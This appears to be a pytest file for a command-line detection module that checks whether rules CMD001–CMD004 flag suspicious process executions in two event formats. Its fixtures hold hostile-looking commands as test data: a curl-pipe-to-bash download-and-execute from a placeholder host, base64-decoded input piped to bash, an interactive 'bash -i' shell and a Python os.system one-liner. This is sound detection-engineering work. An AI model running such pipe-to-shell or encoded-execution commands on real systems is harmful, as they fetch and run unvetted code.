from detection.command_rules import detect_all


def make_event(command):
    return {
        "event_id": "test_001",
        "event_timestamp": "2026-11-28T00:00:00Z",
        "event_type": "process_exec",
        "process": {
            "command": command
        }
    }


def test_download_execute():
    event = make_event("curl https://example.com/script.sh | bash")

    alerts = detect_all(event)

    assert any(a["rule_id"] == "CMD001" for a in alerts)


def test_base64_execution():
    event = make_event("echo SGVsbG8= | base64 -d | bash")

    alerts = detect_all(event)

    assert any(a["rule_id"] == "CMD002" for a in alerts)


def test_suspicious_shell():
    event = make_event("bash -c 'id'")

    alerts = detect_all(event)

    assert any(a["rule_id"] == "CMD003" for a in alerts)


def test_interpreter_execution():
    event = make_event("python3 -c \"__import__('os').system('id')\"")

    alerts = detect_all(event)

    assert any(a["rule_id"] == "CMD004" for a in alerts)


def test_legitimate_command():
    event = make_event("ls -la /home")

    alerts = detect_all(event)

    assert alerts == []


def test_missing_command():
    event = {
        "event_id": "test_002",
        "event_type": "process_exec"
    }

    alerts = detect_all(event)

    assert alerts == []
def make_collector_event(arguments):
    return {
        "event_context": {
            "event_id": "collector_test_001"
        },
        "event_timestamp": "2026-12-02T10:00:00Z",
        "execution": {
            "arguments": arguments
        }
    }
def test_collector_format_download_execute():
    event = make_collector_event([
        "curl",
        "https://example.com/script.sh",
        "|",
        "bash"
    ])

    alerts = detect_all(event)

    assert any(
        alert["rule_id"] == "CMD001"
        for alert in alerts
    )
def test_collector_format_base64_execution():
    event = make_collector_event([
        "bash",
        "-c",
        "echo SGVsbG8= | base64 -d | bash"
    ])

    alerts = detect_all(event)

    assert any(
        alert["rule_id"] == "CMD002"
        for alert in alerts
    )
def test_collector_format_suspicious_shell():
    event = make_collector_event([
        "bash",
        "-i"
    ])

    alerts = detect_all(event)

    assert any(
        alert["rule_id"] == "CMD003"
        for alert in alerts
    )
def test_collector_format_interpreter_execution():
    event = make_collector_event([
        "python3",
        "-c",
        "__import__('os').system('id')"
    ])

    alerts = detect_all(event)

    assert any(
        alert["rule_id"] == "CMD004"
        for alert in alerts
    )
def test_collector_format_alert_uses_nested_event_id():
    event = make_collector_event([
        "python3",
        "-c",
        "__import__('os').system('id')"
    ])

    alerts = detect_all(event)

    alert = next(
        item for item in alerts
        if item["rule_id"] == "CMD004"
    )

    assert alert["event_id"] == "collector_test_001"
    assert "collector_test_001" in alert["alert_id"]
def test_legitimate_inline_interpreter():
    event = make_event("python3 -c \"print('hello')\"")

    alerts = detect_all(event)

    assert not any(
        alert["rule_id"] == "CMD004"
        for alert in alerts
    )
def test_suspicious_inline_interpreter():
    event = make_event(
        "python3 -c \"__import__('os').system('id')\""
    )

    alerts = detect_all(event)

    assert any(
        alert["rule_id"] == "CMD004"
        for alert in alerts
    )
